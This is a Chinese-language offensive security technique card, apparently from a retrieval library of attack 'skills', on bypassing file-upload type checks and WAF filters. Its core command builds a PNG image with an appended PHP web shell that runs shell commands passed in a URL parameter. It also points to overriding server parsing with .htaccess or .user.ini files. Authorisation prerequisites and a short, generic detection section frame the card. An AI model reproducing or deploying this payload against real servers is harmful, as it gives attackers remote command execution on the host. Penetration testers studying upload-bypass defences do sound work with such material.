---
title: "文件上传：类型与解析绕过"
severity: critical
product: ""
versions: ""
ports: ""
keywords: "文件上传,类型与解析绕过,next-gen,appsec,upload-bypass-bypass,md,类型与解析绕过｜web应用安全·绕过阶段｜文件上传,——,过滤,waf,绕过"
entry: "- 绕过后行为与直接利用一致，记录 WAF 拦截特征"
verified: false
sources: "HACKSEEK · next-gen/appsec/upload-bypass-bypass.md"
---

# 文件上传：类型与解析绕过

> 域：Web应用安全 · 阶段：绕过 · 难度：进阶
> 定位：文件上传：类型与解析绕过 —— 过滤/WAF 绕过

## 目标与场景
上传面是 RCE 高发区：黑名单/白名单/内容检测三层逐个击破。

## 前置条件
- 已获书面授权（目标/范围/时间窗）
- 工作目录可写，工具链可用（见核心命令）
- 记录每步输出到现场记录文件

## 操作步骤
1. 核对授权范围与本条技能的适用性
2. 准备环境与目标信息（前置条件逐项确认）
3. 按核心命令从轻到重逐条执行，观察输出
4. 按验证方法确认效果，失败查『常见失败与修正』

## 核心命令
```bash
# 内容检测绕过：GIF 头伪装/图片马/二次渲染对抗
python - <<'EOF'
from PIL import Image
im=Image.new('RGB',(100,100)); im.save('shell.png')
open('shell.png','ab').write(b'<?php system($_GET[0]);?>')
EOF
# .htaccess/.user.ini 覆盖解析（Apache/Nginx 差异）
```

## 验证方法
- 绕过后行为与直接利用一致，记录 WAF 拦截特征

## 常见失败与修正
- 编码/引号问题：Windows 命令注意单引号路径与 -gt/-eq 比较
- 网络受限：先探测出网与 DNS，再判断是否需要代理

## 防守视角（检测与加固）
- 对应攻击面收敛：最小权限 + 日志留存该类操作痕迹
- 对核心命令中的探测行为建立告警基线

## 关联检索
- 用 skill_search 检索：upload-bypass
- 用 skill_search 检索：bypass
- 用 skill_search 检索：WAF
